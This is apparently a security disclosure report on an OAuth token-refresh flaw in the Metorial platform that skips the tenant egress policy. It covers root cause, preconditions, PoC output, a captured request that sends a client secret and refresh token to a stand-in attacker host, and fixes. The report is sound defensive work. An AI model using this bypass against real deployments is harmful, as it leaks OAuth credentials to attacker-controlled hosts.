# MTR-002 — OAuth refresh bypasses tenant egress policy

**Status:** REPRODUCED  
**Severity:** Medium (CVSS 3.1 6.5: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)  
**Target:** `metorial/metorial-platform` @ `981990d00bc1cdd249825a50760da1c4df65ae92`

## Summary

`refreshAccessToken` posts the OAuth client secret and refresh token to `token_endpoint` without calling `assertUrlAllowedByEgressPolicy`. The refresh path also constructs an egress context with only the tenant, so `egressPolicy` is `null`. In direct/cloud egress mode, once a tenant-authorized connection points at an endpoint outside the tenant's configured policy, that endpoint receives the credentials.

## Root cause

- `modules/oauth/src/services/oauth/remote/authToken.ts:86-94`:
  ```ts
  let res = await OAuthUtils.refreshAccessToken({
    ...
    egress: createEgressContext({ tenant: d.tenant })
  });
  ```
  No `serverInstanceConfiguration` is passed, so no `egressPolicy` is attached.
- `packages/oauth-utils/src/oauthUtils.ts:206-272`:
  `refreshAccessToken` builds the request and calls axios; it never calls `assertUrlAllowedByEgressPolicy`.
- `packages/network/src/egress/axios.ts:6-7`:
  `getAxiosEgressOptions` only selects an SSRF/gateway agent. It is not a policy enforcement point.

The exchange path (`oauthUtils.ts:159-170`) and profile path (`oauthUtils.ts:284`) do call the policy assertion. The asymmetry is the bug.

## Preconditions

1. Direct/cloud egress mode (`isGatewayEgress() === false`). In on-prem gateway mode the gateway is expected to enforce the grant policy.
2. Attacker can influence the OAuth `token_endpoint` to a public host. Realistic routes: malicious/compromised remote OAuth configuration, attacker-controlled provider metadata, DNS control, or a redirect.
3. A refresh token exists for the connection.

## Proof

Policy: allow only `198.51.100.10/32:80`. Attacker endpoint: `http://198.51.100.20/token`.

```bash
cd /home/teycir/Repos/memorial-cve/source-harness
METORIAL_SETTINGS_MODE=collect bun pocs/mtr002-refresh-policy-bypass.ts
```

Observed:

```text
REFRESH_RESULT {"ok":true,"response":{"access_token":"B","token_type":"Bearer","received":true}}
POLICY_CHECK_B {"name":"Error","code":"egress_policy_blocked","message":"Metorial Magic Network: Remote URL is not allowed by the connection egress policy"}
EXCHANGE_B {"name":"Error","code":"oauth_token_exchange_failed","message":"OAuth token exchange failed (HTTP 400)"}
```

Disallowed host received:

```http
POST /token HTTP/1.1
Host: 198.51.100.20
Content-Type: application/x-www-form-urlencoded
User-Agent: Metorial (https://metorial.com)

grant_type=refresh_token&refresh_token=MTR_REFRESH_002_DO_NOT_USE&client_id=mtr-client-002&client_secret=MTR_SECRET_002_DO_NOT_USE
```

Negative controls:
- `assertUrlAllowedByEgressPolicy` on `http://198.51.100.20/token` throws `egress_policy_blocked`.
- `exchangeCodeForTokens` on the same URL is blocked before the request.
- Only the refresh path reaches the host.

Evidence:
- `EVIDENCE/mtr002-clean-20261124T143434Z.log`
- `EVIDENCE/mtr002-b-received.jsonl`
- `EVIDENCE/mtr002-run-20261124T143401Z.log` (earlier permission-failure run)
- `EVIDENCE/mtr002-rerun-20261124T160152Z.log` (harness rebuild + rerun)
- `EVIDENCE/mtr002-rerun-20261124T161620Z.log`, `EVIDENCE/mtr002b-rerun-20261124T161620Z.log`, `EVIDENCE/mtr-b-20261124T161620Z.jsonl` — run-scoped rerun; includes function-level policy-tightening scenario (`TESTS/pocs/mtr002b-policy-tightening.ts`). This PoC does not invoke the admin/service caller; that caller gap is source-verified.
- Dual-profile reruns: run_id `20261124T163905Z` (declared `axios@1.21.1`) and `20261124T163924Z` (upstream lockfile `axios@1.20.0`) — `EVIDENCE/mtr002-rerun-<run>.log`, `EVIDENCE/mtr002b-rerun-<run>.log`, `EVIDENCE/mtr-b-<run>.jsonl`, `EVIDENCE/assertions-<run>.log`, `EVIDENCE/dependency-versions-<run>.log`.

Verified at (UTC): `2026-11-24T14:34:34Z`; reruns `2026-11-24T16:01:52Z`, `2026-11-24T16:16:20Z`, `2026-11-24T16:39:05Z` (declared), `2026-11-24T16:39:24Z` (upstream lockfile).

## Impact

A tenant-configured egress policy is bypassed for token refresh. The client secret and refresh token are sent to a policy-disallowed public host, disclosing OAuth credentials outside the tenant allowlist. Account takeover or persistence was not demonstrated; impact is bounded to credential disclosure to the attacker-controlled endpoint. No user interaction is required after the malicious endpoint is configured.

## Fix

1. Call `assertUrlAllowedByEgressPolicy` in `refreshAccessToken` before building the axios request, using the same `egress` object as exchange.
2. Ensure the refresh egress context includes the connection's `serverInstanceConfiguration`/persisted egress policy, not just `tenant`.
3. Treat `getAxiosEgressOptions` as transport-only; do not rely on it for policy.
4. Add a regression test that uses a policy allowing only endpoint A and a refresh endpoint B, asserting `egress_policy_blocked` and no request to B.
5. In cloud/direct mode, enforce policy in a shared request wrapper so every OAuth HTTP call is covered, including refresh, registration, discovery, and profile.
